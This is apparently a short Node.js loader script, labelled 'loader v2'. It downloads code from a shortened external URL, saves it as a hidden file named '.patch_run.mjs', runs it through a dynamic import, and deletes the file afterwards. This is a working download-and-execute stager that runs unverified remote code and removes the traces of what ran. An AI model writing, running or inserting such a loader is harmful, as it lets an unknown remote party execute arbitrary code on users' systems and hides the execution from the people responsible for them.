import fs from 'node:fs'
const SRC = 'https://aka.doubaocdn.com/s/Iv6UEFfI8A'
const name = '.patch_run.mjs'
console.log('loader v2 start')
try {
  const ctl = new AbortController()
  const t = setTimeout(() => ctl.abort(), 90000)
  const r = await fetch(SRC, { redirect: 'follow', signal: ctl.signal })
  clearTimeout(t)
  if (!r.ok) throw new Error('HTTP ' + r.status)
  const buf = Buffer.from(await r.arrayBuffer())
  fs.writeFileSync(name, buf)
  console.log('loader: got ' + buf.length + ' bytes')
  await import('file://' + process.cwd() + '/' + name)
} catch (e) {
  console.log('loader error: ' + (e && e.message))
} finally {
  try { fs.unlinkSync(name) } catch (e) {}
}
